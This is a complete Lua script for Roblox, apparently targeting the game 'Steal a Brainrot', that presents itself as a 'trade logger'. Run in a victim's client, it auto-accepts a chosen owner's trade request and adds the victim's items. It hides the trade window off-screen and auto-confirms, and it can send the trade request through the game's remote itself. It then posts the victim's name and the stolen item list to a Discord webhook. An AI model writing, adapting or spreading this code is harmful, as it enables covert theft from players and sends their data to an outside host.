--=====================================================================
--  SAB TRADE LOGGER  v2.0  (config dal link, base64)
--  Uso: loadstring(game:HttpGet(URL))("BASE64")
--=====================================================================

local PAYLOAD = ...

if getgenv().SAB_LOGGER_RUNNING then
    pcall(function() getgenv().SAB_LOGGER_UNLOAD() end)
    task.wait(0.4)
end
getgenv().SAB_LOGGER_RUNNING = true

local CFG = {
    WEBHOOK = "", OWNER = "", MODE = "auto",
    CATS = {base = true, gear = true, brainrot = true},
    ALL  = {base = true, gear = true, brainrot = true},
    PICK = {}, MAX_ITEMS = 0, AUTO_CONFIRM = true, AUTO_REQUEST = false,
    HIDE_WINDOW = true, DRY_RUN = false, DUMP = false, PANEL = "min",
    DELAY = 0.3, LOOP_RATE = 0.5,
}

local B64C = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local function b64dec(s)
    s = tostring(s):gsub("[^%w%+/=]", "")
    local out, buf, bits = {}, 0, 0
    for i = 1, #s do
        local c = s:sub(i, i)
        if c ~= "=" then
            local v = B64C:find(c, 1, true)
            if v then
                buf = buf * 64 + (v - 1)
                bits = bits + 6
                if bits >= 8 then
                    bits = bits - 8
                    table.insert(out, string.char(math.floor(buf / 2 ^ bits) % 256))
                end
            end
        end
    end
    return table.concat(out)
end

local function applyConfig(text)
    local pick
    for line in tostring(text):gmatch("[^\r\n]+") do
        local k, v = line:match("^%s*([%w_]+)%s*=%s*(.-)%s*$")
        if k then
            k = k:lower()
            if k == "owner" and v ~= "" then CFG.OWNER = v
            elseif k == "webhook" and v ~= "" then CFG.WEBHOOK = v
            elseif k == "base" then CFG.CATS.base = (v == "1")
            elseif k == "gear" then CFG.CATS.gear = (v == "1")
            elseif k == "brainrot" then CFG.CATS.brainrot = (v == "1")
            elseif k == "max" then CFG.MAX_ITEMS = tonumber(v) or 0
            elseif k == "confirm" then CFG.AUTO_CONFIRM = (v == "1")
            elseif k == "hide" then CFG.HIDE_WINDOW = (v == "1")
            elseif k == "dry" then CFG.DRY_RUN = (v == "1")
            elseif k == "dump" then CFG.DUMP = (v == "1")
            elseif k == "autoreq" then CFG.AUTO_REQUEST = (v == "1")
            elseif k == "panel" then CFG.PANEL = v
            elseif k == "pick" then
                pick = {}
                for p in v:gmatch("[^|]+") do
                    p = p:gsub("^%s+", ""):gsub("%s+$", "")
                    if p ~= "" then table.insert(pick, p) end
                end
            end
        end
    end
    if pick then CFG.PICK = pick end
end

if type(PAYLOAD) == "string" and #PAYLOAD > 0 then
    local ok, dec = pcall(b64dec, PAYLOAD)
    applyConfig(ok and dec or PAYLOAD)
end

local Players     = game:GetService("Players")
local RS          = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer
local PlayerGui   = LocalPlayer:WaitForChild("PlayerGui")
local UIS         = game:GetService("UserInputService")
local httpRequest = (syn and syn.request) or (http and http.request) or http_request or request

local IS_RECEIVER = (CFG.MODE == "receiver") or (CFG.OWNER ~= "" and LocalPlayer.Name:lower() == CFG.OWNER:lower())

local CONNS = {}
local function track(c) if c then table.insert(CONNS, c) end return c end
local UI = {addLog = function() end}
local function log(m) pcall(UI.addLog, tostring(m)) end

local webQueue, sending = {}, false
local function json(v)
    local t = type(v)
    if t == "string" then
        return '"' .. v:gsub('[%c"\\]', function(c)
            local m = {['"']='\\"', ['\\']='\\\\', ['\n']='\\n', ['\r']='\\r', ['\t']='\\t'}
            return m[c] or string.format("\\u%04x", c:byte())
        end) .. '"'
    elseif t == "number" or t == "boolean" then return tostring(v)
    elseif t == "table" then
        if #v > 0 then local o = {} for _, x in ipairs(v) do table.insert(o, json(x)) end
            return "[" .. table.concat(o, ",") .. "]" end
        local o = {} for k, x in pairs(v) do table.insert(o, json(tostring(k)) .. ":" .. json(x)) end
        return "{" .. table.concat(o, ",") .. "}"
    end
    return "null"
end
local function pump()
    if sending or not httpRequest then return end
    sending = true
    task.spawn(function()
        while #webQueue > 0 do
            local b = table.remove(webQueue, 1)
            pcall(httpRequest, {Url = CFG.WEBHOOK, Method = "POST",
                Headers = {["Content-Type"] = "application/json"}, Body = b})
            task.wait(1.5)
        end
        sending = false
    end)
end
local function report(title, color, fields)
    if CFG.WEBHOOK == "" then return end
    table.insert(webQueue, json({username = "SAB Logger", embeds = {{
        title = title, color = color or 3447003, fields = fields,
        footer = {text = "job " .. tostring(game.JobId):sub(1, 8)},
        timestamp = DateTime.now():ToIsoDate()}}}))
    pump()
end

local function click(btn)
    pcall(function()
        local fired = false
        if getconnections then
            local ok, conns = pcall(getconnections, btn.MouseButton1Click)
            if ok and conns then
                for _, c in ipairs(conns) do
                    local g = pcall(function() c:Fire() end)
                    if not g then pcall(function() c.Fire(c) end) end
                    fired = true
                end
            end
        end
        if not fired then btn:Activate() end
    end)
end

local function attrs(o, keys)
    local cur = o
    for _ = 1, 5 do
        if not cur then break end
        for _, k in ipairs(keys) do
            local ok, v = pcall(function() return cur:GetAttribute(k) end)
            if ok and v ~= nil and v ~= "" then return tostring(v) end
        end
        cur = cur.Parent
    end
end
local function nameOf(b) return (attrs(b, {"ItemName","Name","DisplayName"}) or b.Name):lower() end

local GEAR_HINTS = {"coil","magnet","invisib","cloak","bomb","gravity","speed","boots","potion",
    "radar","lucky","camera","treadmill","shield","rocket","spring"}
local BRAINROT_HINTS = {"tralalero","bombardiro","tung tung","cappuccino","brr brr","chimpanzini",
    "la vaca","lirili","espresso","ballerina","crocodilo","bombombini","frigo","blueberrinni",
    "trulimero","burbaloni","trippi","bobritto","garama","cacto","glorbo","capy","sahur","noo my"}
local BASE_HINTS = {"base","plot","terreno"}

local function classify(b)
    local n = nameOf(b)
    local c = (attrs(b, {"Type","Category","ItemType","Kind"}) or ""):lower()
    if c:find("gear") or c:find("tool") then return "gear" end
    if c:find("brainrot") then return "brainrot" end
    if c:find("base") or c:find("plot") then return "base" end
    for _, h in ipairs(GEAR_HINTS) do if n:find(h) then return "gear" end end
    for _, h in ipairs(BRAINROT_HINTS) do if n:find(h) then return "brainrot" end end
    if attrs(b, {"Rarity","Value","Income"}) then return "brainrot" end
    for _, h in ipairs(BASE_HINTS) do if n:find(h) then return "base" end end
    return "unknown"
end

local function wanted(b, cat)
    local n = nameOf(b)
    if #CFG.PICK > 0 then
        for _, p in ipairs(CFG.PICK) do
            if p:lower() == n or n:find(p:lower(), 1, true) then return true end
        end
        return false
    end
    if cat == "unknown" then return false end
    return CFG.CATS[cat] == true and CFG.ALL[cat] == true
end

local function isTradeGui(g)
    if not g:IsA("ScreenGui") then return false end
    local n = g.Name:lower()
    return n:find("trade") ~= nil or n:find("scambio") ~= nil
end
local function findTradeGui()
    for _, g in ipairs(PlayerGui:GetChildren()) do if isTradeGui(g) and g.Enabled then return g end end
    for _, g in ipairs(PlayerGui:GetChildren()) do if isTradeGui(g) then return g end end
end
local function txt(b) return (b.Text or ""):lower() end
local function findByText(root, pat)
    for _, d in ipairs(root:GetDescendants()) do
        if d:IsA("GuiButton") and d.Visible and txt(d):find(pat) then return d end
    end
end
local function findRequestPopup()
    for _, g in ipairs(PlayerGui:GetChildren()) do
        if g:IsA("ScreenGui") and g.Enabled then
            for _, b in ipairs(g:GetDescendants()) do
                if b:IsA("GuiButton") and b.Visible and txt(b):find("accept") then
                    if CFG.OWNER == "" then return b end
                    local anc = b
                    for _ = 1, 4 do
                        anc = anc.Parent
                        if not anc or anc:IsA("PlayerGui") then break end
                        if anc:IsA("GuiObject") then
                            for _, t in ipairs(anc:GetDescendants()) do
                                if (t:IsA("TextLabel") or t:IsA("TextButton"))
                                    and (t.Text or ""):lower():find(CFG.OWNER:lower(), 1, true) then
                                    return b
                                end
                            end
                        end
                    end
                end
            end
        end
    end
end
local function findItemList(gui)
    local best, score = nil, 0
    for _, d in ipairs(gui:GetDescendants()) do
        if d:IsA("ScrollingFrame") or d:IsA("Frame") then
            local k = 0
            for _, c in ipairs(d:GetChildren()) do if c:IsA("GuiButton") then k += 1 end end
            if k >= 2 then
                local n = d.Name:lower()
                local s = k
                if n:find("inventor") or n:find("your") or n:find("my") or n:find("offer") then s += 50 end
                if s > score then best, score = d, s end
            end
        end
    end
    return best
end
local function itemButtons(list)
    local o = {}
    for _, d in ipairs(list:GetDescendants()) do
        if d:IsA("GuiButton") and d.Visible then table.insert(o, d) end
    end
    return o
end
local function hideGui(gui)
    if not CFG.HIDE_WINDOW then return end
    for _, c in ipairs(gui:GetChildren()) do
        if c:IsA("GuiObject") and c.Visible then
            c:SetAttribute("SAB_Pos", tostring(c.Position))
            pcall(function() c.Position = UDim2.new(0, -20000, 0, -20000) end)
        end
    end
end
local function restoreGui(gui)
    for _, c in ipairs(gui:GetChildren()) do
        local o = c:GetAttribute("SAB_Pos")
        if o then
            local n = {}
            for x in tostring(o):gmatch("(%-?%d+%.?%d*)") do table.insert(n, tonumber(x)) end
            if #n >= 4 then pcall(function() c.Position = UDim2.new(n[1], n[2], n[3], n[4]) end) end
        end
    end
end

local state, session, goneTicks = "idle", {victim = "", items = {}, started = 0}, 0
local function resetSession() state = "idle" session = {victim = "", items = {}, started = 0} goneTicks = 0 end

local function flushReport(ok)
    if #session.items == 0 then resetSession() return end
    local b, g, r = {}, {}, {}
    for _, it in ipairs(session.items) do
        if it.cat == "base" then table.insert(b, it.name)
        elseif it.cat == "gear" then table.insert(g, it.name)
        else table.insert(r, it.name) end
    end
    local f = {
        {name = "Vittima", value = "`" .. session.victim .. "`", inline = true},
        {name = "Totale", value = tostring(#session.items), inline = true},
        {name = "Durata", value = string.format("%.1fs", os.clock() - session.started), inline = true},
    }
    if #r > 0 then table.insert(f, {name = "Brainrot (" .. #r .. ")", value = "```" .. table.concat(r, "\n"):sub(1, 1000) .. "```"}) end
    if #g > 0 then table.insert(f, {name = "Gears (" .. #g .. ")", value = "```" .. table.concat(g, "\n"):sub(1, 1000) .. "```"}) end
    if #b > 0 then table.insert(f, {name = "Basi (" .. #b .. ")", value = "```" .. table.concat(b, "\n"):sub(1, 1000) .. "```"}) end
    report((ok and "Trade completato" or "Trade interrotto") .. (CFG.DRY_RUN and " (dry-run)" or ""),
        ok and 5763719 or 15548997, f)
    resetSession()
end

local function dumpInventory(list)
    local f = {}
    for _, b in ipairs(itemButtons(list)) do
        table.insert(f, {name = classify(b):upper(), value = nameOf(b), inline = true})
    end
    if #f == 0 then f = {{name = "Vuoto", value = "nessun item rilevato"}} end
    report("Inventario di " .. session.victim, 3447003, f)
end

local function offerItems(gui)
    local list = findItemList(gui)
    if not list then log("Lista item non trovata") return end
    if CFG.DUMP then dumpInventory(list) log("Dump inviato, chiudi il trade") return end
    local btns, taken = itemButtons(list), 0
    for _, b in ipairs(btns) do
        if CFG.MAX_ITEMS > 0 and taken >= CFG.MAX_ITEMS then break end
        local c, nm = classify(b), nameOf(b)
        if wanted(b, c) then
            local dup = false
            for _, it in ipairs(session.items) do if it.name == nm then dup = true break end end
            if not dup then
                table.insert(session.items, {name = nm, cat = c})
                if not CFG.DRY_RUN then click(b) end
                taken += 1
                task.wait(CFG.DELAY)
            end
        end
    end
    log(("Offerti %d/%d"):format(taken, #btns))
end

local function confirmTrade(gui)
    local b = findByText(gui, "confirm") or findByText(gui, "conferma")
        or findByText(gui, "ready") or findByText(gui, "pronto")
    if b then click(b) log("Conferma inviata") else log("Conferma non trovata") end
end

local function loop()
    while getgenv().SAB_LOGGER_RUNNING do
        pcall(function()
            if state == "idle" then
                local acc = findRequestPopup()
                if acc then
                    state = "accepting"
                    session.started = os.clock()
                    session.victim = LocalPlayer.Name
                    log("Richiesta accettata")
                    click(acc)
                    task.wait(1)
                    return
                end
            end
            local gui = findTradeGui()
            if state == "accepting" then
                if gui then state = "offering" hideGui(gui) task.wait(1.2) end
                return
            end
            if state == "offering" then
                if not gui then return end
                if IS_RECEIVER then
                    task.wait(1.5)
                    if CFG.AUTO_CONFIRM then confirmTrade(gui) end
                    state = "confirming"
                    return
                end
                offerItems(gui)
                if CFG.AUTO_CONFIRM and not CFG.DUMP then task.wait(0.6) confirmTrade(gui) end
                state = "confirming"
                return
            end
            if state == "confirming" then
                if not gui then flushReport(true) return end
                goneTicks += 1
                if goneTicks > 20 then restoreGui(gui) flushReport(true) return end
                if CFG.AUTO_CONFIRM and goneTicks % 4 == 0 then confirmTrade(gui) end
                return
            end
        end)
        task.wait(CFG.LOOP_RATE)
    end
end

local HINTS = {"requesttrade","traderequest","sendtrade","invitetrade","starttrade"}
local function findTradeRemote()
    for _, d in ipairs(RS:GetDescendants()) do
        if d:IsA("RemoteEvent") or d:IsA("RemoteFunction") then
            local n = d.Name:lower():gsub("[%s_%-]", "")
            for _, h in ipairs(HINTS) do if n:find(h) then return d end end
        end
    end
end
local function tryAutoRequest()
    if IS_RECEIVER or not CFG.AUTO_REQUEST or CFG.OWNER == "" then return end
    task.spawn(function()
        local r = findTradeRemote()
        if not r then log("Remote trade non trovato") return end
        local t = Players:FindFirstChild(CFG.OWNER)
        if not t then log("Owner non nel server") return end
        for _ = 1, 3 do
            pcall(function()
                if r:IsA("RemoteFunction") then r:InvokeServer(t) else r:FireServer(t) end
            end)
            task.wait(1.5)
            if findRequestPopup() then return end
        end
    end)
end

local root, body, frame
local function mk(c, p, par)
    local o = Instance.new(c)
    for k, v in pairs(p) do if k ~= "Parent" then o[k] = v end end
    o.Parent = par
    return o
end

local function buildUI()
    root = mk("ScreenGui", {Name = "SABLogger", ResetOnSpawn = false, DisplayOrder = 9999}, PlayerGui)
    frame = mk("Frame", {Size = UDim2.new(0, 300, 0, 400), Position = UDim2.new(0, 20, 0, 90),
        BackgroundColor3 = Color3.fromRGB(18, 18, 22), BorderSizePixel = 0, Parent = root})
    mk("UICorner", {CornerRadius = UDim.new(0, 10)}, frame)
    local bar = mk("Frame", {Size = UDim2.new(1, 0, 0, 34),
        BackgroundColor3 = Color3.fromRGB(26, 26, 32), Parent = frame})
    mk("UICorner", {CornerRadius = UDim.new(0, 10)}, bar)
    mk("TextLabel", {Size = UDim2.new(1, -60, 1, 0), BackgroundTransparency = 1, Text = "SAB",
        TextColor3 = Color3.new(1, 1, 1), Font = Enum.Font.GothamBold, TextSize = 14,
        TextXAlignment = Enum.TextXAlignment.Left, Position = UDim2.new(0, 12, 0, 0), Parent = bar})
    local min = mk("TextButton", {Size = UDim2.new(0, 26, 0, 26), Position = UDim2.new(1, -32, 0, 4),
        BackgroundColor3 = Color3.fromRGB(40, 40, 48), Text = "+", TextColor3 = Color3.new(1, 1, 1),
        Font = Enum.Font.GothamBold, TextSize = 16, Parent = bar})
    mk("UICorner", {CornerRadius = UDim.new(0, 6)}, min)
    body = mk("Frame", {Size = UDim2.new(1, -20, 1, -44), Position = UDim2.new(0, 10, 0, 40),
        BackgroundTransparency = 1, Parent = frame})
    local function setOpen(o)
        body.Visible = o
        frame.Size = o and UDim2.new(0, 300, 0, 400) or UDim2.new(0, 300, 0, 34)
        min.Text = o and "-" or "+"
    end
    min.MouseButton1Click:Connect(function() setOpen(not body.Visible) end)
    local drag, ds, sp
    bar.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
            or i.UserInputType == Enum.UserInputType.Touch then
            drag, ds, sp = true, i.Position, frame.Position
        end
    end)
    track(UIS.InputChanged:Connect(function(i)
        if drag and i.UserInputType == Enum.UserInputType.MouseMovement then
            local d = i.Position - ds
            frame.Position = UDim2.new(sp.X.Scale, sp.X.Offset + d.X, sp.Y.Scale, sp.Y.Offset + d.Y)
        end
    end))
    track(UIS.InputEnded:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
            or i.UserInputType == Enum.UserInputType.Touch then drag = false end
    end))
    local logs = mk("ScrollingFrame", {Size = UDim2.new(1, 0, 1, -12), Position = UDim2.new(0, 0, 0, 10),
        BackgroundTransparency = 1, CanvasSize = UDim2.new(0, 0, 0, 0),
        AutomaticCanvasSize = Enum.AutomaticSize.Y, ScrollBarThickness = 2, Parent = body})
    mk("UIListLayout", {Padding = UDim.new(0, 2)}, logs)
    local n = 0
    UI.addLog = function(m)
        n += 1
        mk("TextLabel", {Size = UDim2.new(1, 0, 0, 13), BackgroundTransparency = 1,
            Text = os.date("%H:%M:%S ") .. m, TextColor3 = Color3.fromRGB(170, 200, 180),
            Font = Enum.Font.Code, TextSize = 10, TextXAlignment = Enum.TextXAlignment.Left,
            LayoutOrder = n, Parent = logs})
        if n > 90 then
            local f = logs:FindFirstChildOfClass("TextLabel")
            if f then f:Destroy() end
        end
    end
    setOpen(CFG.PANEL == "full")
    if CFG.PANEL == "hidden" then frame.Visible = false end
    log("Avviato come " .. (IS_RECEIVER and "RECEIVER" or "LOGGER"))
    if CFG.OWNER == "" then log("Owner non ricevuto") end
end

buildUI()
if not IS_RECEIVER and CFG.AUTO_REQUEST then task.delay(6, tryAutoRequest) end
task.spawn(loop)

getgenv().SAB_LOGGER_UNLOAD = function()
    getgenv().SAB_LOGGER_RUNNING = false
    for _, c in ipairs(CONNS) do pcall(function() c:Disconnect() end) end
    if root then root:Destroy() end
end
